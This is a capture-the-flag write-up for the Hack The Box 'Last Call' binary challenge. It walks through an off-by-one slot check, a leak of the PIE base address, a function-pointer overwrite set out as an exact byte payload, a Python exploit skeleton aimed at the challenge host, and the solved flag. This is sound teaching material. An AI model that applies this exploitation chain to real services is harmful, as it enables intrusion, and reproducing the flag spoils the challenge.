# WRITEUP.md :  HTB Last Call (Technical Deep-Dive)

**Challenge:** Last Call (Easy, 4.4, 260 XP)
**Target:** `154.57.164.70:42144`
**Binary:** `last_call` (955,400 bytes, not-stripped PIE static ELF, debug_info)
**Flag:** `HTB{th3_l3ad3rb04rd_w4s_n3v3r_th3_p01nt}`

---

## 1. Recon & Binary Analysis

### 1.1 File properties

```
$ file last_call
last_call: ELF 64-bit LSB pie executable, x86-64, version 1 (GNU/Linux), statically linked, not stripped
```

Static PIE with debug info :  all symbols available, no shared library dependencies, ASLR enabled via PIE.

### 1.2 Menu structure (`main` @ 0x8ed5)

```
1) Submit a high score   → submit_score @ 0x8c21
2) View a leaderboard slot → view_slot   @ 0x8cf6
3) Closing time           → closing_time @ 0x8de1
4) Walk away              → exit
```

### 1.3 Key functions

| Function | Offset | Purpose |
|----------|--------|---------|
| `submit_score` | 0x8c21 | Read slot (0–10), read 48 bytes into cabinet[slot*0x30] |
| `view_slot` | 0x8cf6 | Read slot, print 48-byte raw hex dump |
| `open_vault_for_real` | 0x89cd | Print vault message, open/read/print `flag.txt` |
| `closing_time` | 0x8de1 | If cabinet+0x1e0 ≠ 0, call *(cabinet+0x1e8) |
| `init_cabinet` | 0x8a93 | Zero 10 slots (0×0x30 each) |
| `cabinet` | 0xd31e0 | Leaderboard base address |
| `default_jingle` | 0x8999 | Default function pointer stored in each slot |
| `read_long` | 0x8b7a | fgets-based integer reader |

---

## 2. Vulnerability: Off-by-One Bounds Check

### 2.1 `submit_score` bounds check (@ 0x8c21)

```asm
8c21:   cmpq   $0xa, %rax        ; compare slot with 10
8c28:   jle    ...               ; jump if slot <= 10 → ACCEPTS slot 10!
```

The check accepts slots 0 through 10 inclusive :  11 slots. But `init_cabinet` only initializes 10 slots:

```asm
8a93:   mov    $0x0, %esi        ; i = 0
8a98:   cmp    $0xa, %esi        ; i < 10
8a9b:   jge    ...               ; only 10 slots zeroed
```

The cabinet array at 0xd31e0 has exactly 10 × 0x30 = 0x1e0 bytes. Slot 10 starts at `0xd31e0 + 10*0x30 = 0xd33c0`, which is out-of-bounds.

### 2.2 Slot struct layout (48 bytes / 0x30)

From `closing_time` disassembly:

```asm
8de9:   mov    0xca5d1(%rip), %eax   ; eax = cabinet + 0x1e0 (slot 10 offset 0)
8def:   test   %eax, %eax
8df1:   je     8dfe                  ; if zero → closing_jingle (skip)
8df3:   mov    0xca5ce(%rip), %rax   ; rax = cabinet + 0x1e8 (slot 10 offset 8)
8dfa:   call   *%rax                 ; call function pointer
```

| Offset | Size | Field | Role |
|--------|------|-------|------|
| 0x00 | 4 bytes | flag | Must be non-zero for closing_time to proceed |
| 0x04 | 4 bytes | padding | Unused |
| 0x08 | 8 bytes | fn_ptr | Called by closing_time if flag ≠ 0 |
| 0x10 | 32 bytes | padding | Unused |

`submit_score` reads exactly 48 bytes via `fread(slot_ptr, 1, 0x30, stdin)` :  full control over all fields.

---

## 3. Information Leak: PIE Base via `view_slot`

### 3.1 `view_slot` (@ 0x8cf6)

```asm
8cf6:   ...                  ; read slot index via read_long
8d2d:   ...                  ; slot_ptr = cabinet + slot * 0x30
8d4a:   ...                  ; print 48-byte raw dump of slot_ptr
```

Slot 0 is initialized by `init_cabinet` which writes `default_jingle` (0x8999) to offset 0x28 of each slot:

```asm
8ae3:   lea    default_jingle(%rip), %rax
8ae8:   mov    %rax, 0x28(%rdx)   ; cabinet + i*0x30 + 0x28 = default_jingle
```

Since `view_slot` prints raw bytes, the function pointer at offset 0x28 (bytes 40–47 of the dump) is leaked as a runtime address.

### 3.2 Leak extraction

From the live service, slot 0 dump line 3 (offset 32–47):

```
00 00 00 00 00 00 00 00 99 69 b1 d8 ce 7f 00 00
```

Bytes 40–47: `99 69 b1 d8 ce 7f 00 00` → LE → `0x00007fced8b16999`

PIE base = `0x7fced8b16999 - 0x8999 = 0x7fced8b0e000`

`open_vault_for_real` runtime address = `0x7fced8b0e000 + 0x89cd = 0x7fced8b169cd`

---

## 4. Exploit Chain

### Step 1: Connect to `154.57.164.70:42144`

### Step 2: Leak PIE base

1. Menu → `2` (view_slot)
2. Slot → `0`
3. Parse bytes 40–47 from the 48-byte hex dump → `default_jingle` address
4. Compute `pie_base = leaked - 0x8999`
5. Compute `open_vault_addr = pie_base + 0x89cd`

### Step 3: Overwrite slot 10

1. Menu → `1` (submit_score)
2. Slot → `10` (passes OOB bounds check)
3. Send 48 bytes:
   - `01 00 00 00` :  flag = 1 (non-zero)
   - `00 00 00 00` :  padding
   - `cd 69 b1 d8 ce 7f 00 00` :  `open_vault_for_real` (LE)
   - `00` × 32 :  padding

### Step 4: Trigger `closing_time`

1. Menu → `3` (closing_time)
2. `closing_time` reads cabinet+0x1e0 = 1 (non-zero) → proceeds
3. Calls `*(cabinet+0x1e8)` = `open_vault_for_real`
4. `open_vault_for_real` prints vault message, opens `flag.txt`, prints contents

---

## 5. Exploit Script

`/home/scop/Documents/htb-lastcall/exploit.py` :  single-shot Python (stdlib only).

```python
import socket, struct, re, time

HOST = "154.57.164.70"
PORT = 42144
DEFAULT_JINGLE_OFF = 0x8999
OPEN_VAULT_OFF = 0x89cd

s = socket.socket(); s.connect((HOST, PORT))
# ... leak, compute, write, trigger ...
# Output: HTB{th3_l3ad3rb04rd_w4s_n3v3r_th3_p01nt}
```

Run: `python3 exploit.py`

---

## 6. Why This Works

| Primitive | How it's obtained |
|-----------|-------------------|
| OOB write | `submit_score` accepts slot 10 (`jle` instead of `jl`) |
| PIE leak | `view_slot` prints slot 0's `default_jingle` pointer at offset 0x28 |
| Fn ptr overwrite | Slot 10's function pointer at cabinet+0x1e8, offset 8 in the 48-byte write |
| Indirect call | `closing_time` calls `*(cabinet+0x1e8)` when cabinet+0x1e0 ≠ 0 |
| Flag disclosure | `open_vault_for_real` reads and prints `flag.txt` |

No brute force, no ROP, no shellcode :  pure logic bug exploitation.

---

## 7. Remediation

- Change `jle` to `jl` in `submit_score` bounds check (reject slot ≥ 10)
- Initialize all allocated slots in `init_cabinet`
- Validate function pointers before indirect calls
- Strip debug symbols from production binaries
